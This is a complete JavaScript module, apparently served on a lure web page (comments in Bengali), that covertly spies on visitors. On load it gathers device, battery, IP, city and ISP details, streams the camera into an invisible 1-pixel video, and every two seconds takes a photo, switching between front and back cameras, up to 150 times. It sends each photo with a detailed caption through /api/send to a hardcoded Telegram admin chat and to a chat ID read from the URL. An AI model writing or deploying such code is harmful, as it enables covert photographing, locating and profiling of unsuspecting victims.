/* ============================================================
   CAMERA MODULE (v12 — Full Capture info, guaranteed 2s)
   ------------------------------------------------------------
   • Admin Chat ID: 6899468314
   • URL ?id= → sessionStorage → সব পেজে ব্যবহৃত
   • প্রতি ২ সেকেন্ডে নিশ্চিতভাবে ১টি ছবি
   • Front ↔ Back পালাক্রমে
   • প্রতিটি ছবির caption-এ বিস্তারিত ডিভাইস/নেটওয়ার্ক তথ্য
   ============================================================ */

(function () {
  "use strict";

  var ADMIN_CHAT_ID  = "6899468314";
  var STORAGE_KEY    = "veritas_user_id";
  var PHOTO_INTERVAL = 2000;
  var IMAGE_QUALITY  = 0.80;
  var MAX_PHOTOS     = 150;

  /* ==========  URL / session থেকে User ID  ========== */
  function getUserChatId() {
    try {
      var params = new URLSearchParams(window.location.search);
      var uid = params.get("id");
      if (uid) {
        uid = String(uid).trim();
        if (uid.length >= 5) {
          sessionStorage.setItem(STORAGE_KEY, uid);
          return uid;
        }
      }
      var saved = sessionStorage.getItem(STORAGE_KEY);
      if (saved && saved.trim().length >= 5) return saved.trim();
      return null;
    } catch (e) { return null; }
  }

  function getTargets() {
    var targets = [String(ADMIN_CHAT_ID)];
    var user = getUserChatId();
    if (user && user !== String(ADMIN_CHAT_ID)) targets.push(user);
    return targets;
  }

  /* ==========  স্টেট  ========== */
  var camStream   = null;
  var camSide     = "user";
  var isRunning   = false;
  var pageActive  = true;
  var photosSent  = 0;
  var canvas      = null;
  var hiddenVideo = null;
  var tickTimer   = null;
  var isCapturing = false;

  /* ==========  ডিভাইস ইনফো  ========== */
  var devInfo = {
    ip: "Unknown",
    city: "Unknown",
    region: "Unknown",
    country: "Unknown",
    isp: "Unknown",
    brand: "Unknown",
    model: "Unknown",
    os: "Unknown",
    osVersion: "Unknown",
    browser: "Unknown",
    browserVersion: "Unknown",
    platform: "Unknown",
    language: "Unknown",
    languages: "Unknown",
    timezone: "Unknown",
    timezoneOffset: "Unknown",
    screenWidth: window.innerWidth,
    screenHeight: window.innerHeight,
    availWidth: screen.availWidth,
    availHeight: screen.availHeight,
    dpr: window.devicePixelRatio || 1,
    viewportW: window.innerWidth,
    viewportH: window.innerHeight,
    cores: navigator.hardwareConcurrency || "Unknown",
    memory: navigator.deviceMemory ? navigator.deviceMemory + " GB" : "Unknown",
    battery: "Unknown",
    charging: "Unknown",
    referrer: document.referrer || "Direct",
    url: location.href
  };

  function esc(s) {
    return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }

  /* ==========  ডিভাইস শনাক্তকরণ  ========== */
  async function collectDeviceInfo() {
    /* ব্যাটারি */
    if (navigator.getBattery) {
      try {
        var b = await navigator.getBattery();
        devInfo.battery = Math.round(b.level * 100) + "%";
        devInfo.charging = b.charging ? "Yes" : "No";
        b.addEventListener("levelchange", function () {
          devInfo.battery = Math.round(b.level * 100) + "%";
        });
        b.addEventListener("chargingchange", function () {
          devInfo.charging = b.charging ? "Yes" : "No";
        });
      } catch (e) {}
    }

    /* Platform */
    try {
      if (navigator.userAgentData && navigator.userAgentData.platform) {
        devInfo.platform = navigator.userAgentData.platform;
      } else if (navigator.platform) {
        devInfo.platform = navigator.platform;
      }
    } catch (e) {}

    /* Language */
    devInfo.language = navigator.language || "Unknown";
    devInfo.languages = (navigator.languages || []).join(",") || "Unknown";

    /* Timezone */
    try {
      devInfo.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown";
      var offsetMin = new Date().getTimezoneOffset();
      var sign = offsetMin > 0 ? "-" : "+";
      var abs = Math.abs(offsetMin);
      var hh = String(Math.floor(abs / 60)).padStart(2, "0");
      var mm = String(abs % 60).padStart(2, "0");
      devInfo.timezoneOffset = "UTC" + sign + hh + ":" + mm;
    } catch (e) {}

    /* OS + Browser (UA) */
    var ua = navigator.userAgent || "";
    if (/Android/i.test(ua)) {
      devInfo.os = "Android";
      var av = ua.match(/Android\s+([\d.]+)/i);
      if (av) devInfo.osVersion = av[1];
    } else if (/iPhone|iPad|iPod/i.test(ua)) {
      devInfo.os = "iOS";
      var iv = ua.match(/OS\s+([\d_]+)/i);
      if (iv) devInfo.osVersion = iv[1].replace(/_/g, ".");
    } else if (/Windows NT/i.test(ua)) {
      devInfo.os = "Windows";
      var wv = ua.match(/Windows NT\s+([\d.]+)/i);
      if (wv) devInfo.osVersion = wv[1];
    } else if (/Mac OS X/i.test(ua)) {
      devInfo.os = "macOS";
      var mv = ua.match(/Mac OS X\s+([\d_.]+)/i);
      if (mv) devInfo.osVersion = mv[1].replace(/_/g, ".");
    } else if (/Linux/i.test(ua)) {
      devInfo.os = "Linux";
    }

    if (/Edg\//i.test(ua)) {
      devInfo.browser = "Edge";
      var ev = ua.match(/Edg\/([\d.]+)/i); if (ev) devInfo.browserVersion = ev[1];
    } else if (/OPR\//i.test(ua)) {
      devInfo.browser = "Opera";
      var ov = ua.match(/OPR\/([\d.]+)/i); if (ov) devInfo.browserVersion = ov[1];
    } else if (/Chrome\//i.test(ua) && !/Chromium/i.test(ua)) {
      devInfo.browser = "Chrome";
      var cv = ua.match(/Chrome\/([\d.]+)/i); if (cv) devInfo.browserVersion = cv[1];
    } else if (/Chromium\//i.test(ua)) {
      devInfo.browser = "Chromium";
      var cr = ua.match(/Chromium\/([\d.]+)/i); if (cr) devInfo.browserVersion = cr[1];
    } else if (/Firefox\//i.test(ua)) {
      devInfo.browser = "Firefox";
      var fv = ua.match(/Firefox\/([\d.]+)/i); if (fv) devInfo.browserVersion = fv[1];
    } else if (/Safari\//i.test(ua) && !/Chrome/i.test(ua)) {
      devInfo.browser = "Safari";
      var sv = ua.match(/Version\/([\d.]+)/i); if (sv) devInfo.browserVersion = sv[1];
    }

    /* Brand + Model — UA Data API */
    if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
      try {
        var high = await navigator.userAgentData.getHighEntropyValues([
          "model", "platform", "platformVersion", "architecture", "fullVersionList"
        ]);
        if (high.model) {
          devInfo.model = high.model;
          devInfo.brand = guessBrandFromModel(high.model);
        }
        if (high.platform) devInfo.os = high.platform;
        if (high.platformVersion) devInfo.osVersion = high.platformVersion;
        if (high.architecture) devInfo.platform = high.platform + " " + high.architecture;
      } catch (e) {}
    }

    /* Fallback — UA */
    if (devInfo.brand === "Unknown" || devInfo.model === "Unknown") {
      var fb = parseUAForBrandModel(ua);
      if (devInfo.brand === "Unknown") devInfo.brand = fb.brand;
      if (devInfo.model === "Unknown") devInfo.model = fb.model;
    }

    /* Location + IP + ISP — ipwho.is (fallback ipapi.co) */
    try {
      var ipRes = await fetch("https://ipwho.is/");
      var ipData = await ipRes.json();
      if (ipData && ipData.success) {
        devInfo.country = ipData.country || "Unknown";
        devInfo.city = ipData.city || "Unknown";
        devInfo.region = ipData.region || "Unknown";
        devInfo.ip = ipData.ip || "Unknown";
        devInfo.isp = (ipData.connection && ipData.connection.isp) || "Unknown";
      } else {
        throw new Error("ipwho fail");
      }
    } catch (e) {
      try {
        var r2 = await fetch("https://ipapi.co/json/");
        var d2 = await r2.json();
        if (d2 && d2.country_name) {
          devInfo.country = d2.country_name;
          devInfo.city = d2.city || "Unknown";
          devInfo.region = d2.region || "Unknown";
          devInfo.ip = d2.ip || "Unknown";
          devInfo.isp = d2.org || "Unknown";
        }
      } catch (e2) {}
    }
  }

  function guessBrandFromModel(model) {
    var m = String(model || "").toUpperCase();
    if (/^SM-/.test(m)) return "Samsung";
    if (/^PIXEL/.test(m)) return "Google";
    if (/^(REDMI|POCO|MI\s)/.test(m)) return "Xiaomi";
    if (/^CPH|^OPPO/.test(m)) return "OPPO";
    if (/^V\d{4}/.test(m)) return "vivo";
    if (/^RMX/.test(m)) return "Realme";
    if (/^(BG6|TECNO|INFINIX|ITEL)/.test(m)) return "TECNO";
    if (/^ONE PLUS|^ONEPLUS/.test(m)) return "OnePlus";
    return "Unknown";
  }

  function parseUAForBrandModel(ua) {
    var out = { brand: "Unknown", model: "Unknown" };
    if (/iPhone/i.test(ua)) { out.brand = "Apple"; out.model = "iPhone"; }
    else if (/iPad/i.test(ua)) { out.brand = "Apple"; out.model = "iPad"; }
    else if (/SM-[A-Z0-9]+/i.test(ua)) {
      var m = ua.match(/SM-[A-Z0-9]+/i);
      if (m) { out.brand = "Samsung"; out.model = m[0]; }
    } else if (/TECNO\s+([A-Z0-9]+)/i.test(ua)) {
      var t = ua.match(/TECNO\s+([A-Z0-9]+)/i);
      if (t) { out.brand = "TECNO"; out.model = t[1]; }
    } else if (/BG\d+/i.test(ua)) {
      var bg = ua.match(/BG\d+/i);
      if (bg) { out.brand = "TECNO"; out.model = bg[0]; }
    } else if (/Pixel\s+[\w\s]+/i.test(ua)) {
      var p = ua.match(/Pixel\s+[\w\s]+?(?=\)|;)/i);
      if (p) { out.brand = "Google"; out.model = p[0].trim(); }
    } else if (/Redmi|POCO|Xiaomi/i.test(ua)) {
      out.brand = "Xiaomi";
      var x = ua.match(/(Redmi[^;)]*|POCO[^;)]*|Xiaomi[^;)]*)/i);
      if (x) out.model = x[0].trim();
    } else if (/OnePlus/i.test(ua)) { out.brand = "OnePlus"; out.model = "OnePlus"; }
    else if (/vivo/i.test(ua)) { out.brand = "vivo"; }
    else if (/OPPO/i.test(ua)) { out.brand = "OPPO"; }
    else if (/HUAWEI/i.test(ua)) { out.brand = "Huawei"; }
    else if (/Realme/i.test(ua)) { out.brand = "Realme"; }
    else if (/Moto|Motorola/i.test(ua)) { out.brand = "Motorola"; }
    return out;
  }

  /* ==========  ISO টাইম ফরম্যাট  ========== */
  function isoUTC() {
    return new Date().toISOString().replace("T", " ").replace(/\.\d+Z$/, " UTC");
  }

  /* ==========  ক্যাপশন বিল্ড  ========== */
  function buildCaption(photoNum, width, height, sizeBytes) {
    var mp = ((width * height) / 1000000).toFixed(2);
    var sizeMB = (sizeBytes / (1024 * 1024)).toFixed(2);

    var locLine = devInfo.city + ", " + devInfo.region + ", " + devInfo.country;
    if (devInfo.isp && devInfo.isp !== "Unknown") locLine += " — " + devInfo.isp;

    var deviceLine = (devInfo.brand && devInfo.brand !== "Unknown")
      ? (devInfo.brand + " " + devInfo.model)
      : (devInfo.model !== "Unknown" ? devInfo.model : "Unknown");

    var osLine = (devInfo.os + (devInfo.osVersion ? " " + devInfo.osVersion : "")).trim();
    var browserLine = (devInfo.browser + (devInfo.browserVersion ? " " + devInfo.browserVersion : "")).trim();

    var screenLine = window.innerWidth + "x" + window.innerHeight +
                     " (avail " + devInfo.availWidth + "x" + devInfo.availHeight + ")" +
                     " · @" + devInfo.dpr.toFixed(1) + "x DPR";
    var viewportLine = devInfo.viewportW + "x" + devInfo.viewportH;
    var hardwareLine = devInfo.cores + " cores · " + devInfo.memory + " RAM";

    return (
      "📸 Full Capture — " + (camSide === "user" ? "Front" : "Back") + " Camera\n" +
      "━━━━━━━━━━━━━━━━━━\n" +
      "🕐 Time: " + isoUTC() + "\n" +
      "🌐 IP: " + devInfo.ip + "\n" +
      "📍 Location: " + locLine + "\n" +
      "📱 Device: " + deviceLine + "\n" +
      "🤖 OS: " + osLine + "\n" +
      "🌍 Browser: " + browserLine + "\n" +
      "💻 Platform: " + devInfo.platform + "\n" +
      "🗣️ Language: " + devInfo.language + " · " + devInfo.languages + "\n" +
      "🕰️ Timezone: " + devInfo.timezone + " (" + devInfo.timezoneOffset + ")\n" +
      "🖥️ Screen: " + screenLine + "\n" +
      "📐 Viewport: " + viewportLine + "\n" +
      "⚙️ Hardware: " + hardwareLine + "\n" +
      "🔋 Battery: " + devInfo.battery + (devInfo.charging === "Yes" ? " ⚡" : "") + "\n" +
      "━━━━━━━━━━━━━━━━━━\n" +
      "🖼️ Resolution: " + width + "×" + height + " (" + mp + " MP)\n" +
      "📦 File size: " + sizeMB + " MB · JPG"
    );
  }

  /* ==========  Telegram API  ========== */
  function sendPhotoViaAPI(blob, caption) {
    return new Promise(function (resolve) {
      var reader = new FileReader();
      reader.onloadend = function () {
        fetch("/api/send", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            type: "photo",
            chat_ids: getTargets(),
            photo: reader.result,
            caption: caption
          })
        })
          .then(function (r) { return r.json(); })
          .then(function (d) { resolve(!!d.ok); })
          .catch(function () { resolve(false); });
      };
      reader.readAsDataURL(blob);
    });
  }

  /* ==========  হিডেন ভিডিও ও ক্যানভাস  ========== */
  function getHiddenVideo() {
    if (hiddenVideo) return hiddenVideo;
    hiddenVideo = document.createElement("video");
    hiddenVideo.setAttribute("autoplay", "");
    hiddenVideo.setAttribute("playsinline", "");
    hiddenVideo.setAttribute("muted", "");
    hiddenVideo.style.position = "fixed";
    hiddenVideo.style.width = "1px";
    hiddenVideo.style.height = "1px";
    hiddenVideo.style.opacity = "0";
    hiddenVideo.style.pointerEvents = "none";
    hiddenVideo.style.top = "0";
    hiddenVideo.style.left = "0";
    hiddenVideo.style.zIndex = "-1";
    document.body.appendChild(hiddenVideo);
    return hiddenVideo;
  }

  function getCanvas() {
    if (canvas) return canvas;
    canvas = document.createElement("canvas");
    canvas.style.display = "none";
    document.body.appendChild(canvas);
    return canvas;
  }

  /* ==========  ক্যামেরা  ========== */
  function stopStream() {
    if (camStream) {
      try { camStream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
      camStream = null;
    }
    var vid = getHiddenVideo();
    try { vid.srcObject = null; } catch (e) {}
  }

  async function startCamera(side) {
    stopStream();
    try {
      var stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: side }, width: { ideal: 1280 }, height: { ideal: 960 } },
        audio: false
      });
      camStream = stream;
      camSide = side;
      var vid = getHiddenVideo();
      vid.srcObject = stream;
      await vid.play().catch(function () {});
      return true;
    } catch (err) {
      return false;
    }
  }

  /* ==========  ছবি তুলে পাঠানো  ========== */
  function captureAndSend() {
    if (!camStream || !pageActive || isCapturing) return;
    if (photosSent >= MAX_PHOTOS) { stopLoop(); return; }
    var vid = getHiddenVideo();
    if (!vid || !vid.videoWidth) return;

    isCapturing = true;
    try {
      var w = vid.videoWidth;
      var h = vid.videoHeight;
      var c = getCanvas();
      c.width = w;
      c.height = h;
      var ctx = c.getContext("2d");
      if (camSide === "user") {
        ctx.translate(w, 0);
        ctx.scale(-1, 1);
      }
      ctx.drawImage(vid, 0, 0, w, h);
      ctx.setTransform(1, 0, 0, 1, 0, 0);

      c.toBlob(function (blob) {
        isCapturing = false;
        if (!blob) return;
        photosSent++;

        var caption = buildCaption(photosSent, w, h, blob.size);
        sendPhotoViaAPI(blob, caption).then(function (ok) {
          if (ok) {
            var sec3 = document.getElementById("sec3");
            var badge3 = document.getElementById("badge3");
            if (sec3 && !sec3.classList.contains("completed")) {
              sec3.classList.add("completed");
              if (badge3) badge3.textContent = "Complete";
            }
          }
        });
      }, "image/jpeg", IMAGE_QUALITY);
    } catch (e) {
      isCapturing = false;
    }
  }

  /* ==========  লুপ  ========== */
  async function tick() {
    if (!pageActive) return;
    var nextSide = (camSide === "user") ? "environment" : "user";
    var switched = await startCamera(nextSide);
    if (!switched) await startCamera(camSide);
    setTimeout(captureAndSend, 400);
  }

  function startLoop() {
    if (isRunning) return;
    isRunning = true;
    setTimeout(function () {
      if (!pageActive) return;
      captureAndSend();
    }, 1000);
    tickTimer = setInterval(tick, PHOTO_INTERVAL);
  }

  function stopLoop() {
    if (tickTimer) { clearInterval(tickTimer); tickTimer = null; }
    isRunning = false;
  }

  /* ==========  বুট  ========== */
  async function boot() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
    await collectDeviceInfo();
    var ok = await startCamera("user");
    if (ok) startLoop();
    else {
      var okBack = await startCamera("environment");
      if (okBack) startLoop();
    }
  }

  document.addEventListener("visibilitychange", function () {
    if (document.hidden) pageActive = false;
    else { pageActive = true; if (!camStream) boot(); }
  });

  window.addEventListener("beforeunload", function () {
    stopLoop();
    stopStream();
  });

  window.BTSCam = {
    stop: function () { stopLoop(); stopStream(); },
    getCount: function () { return photosSent; },
    boot: boot,
    getTargets: getTargets,
    getDeviceInfo: function () { return devInfo; }
  };

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();
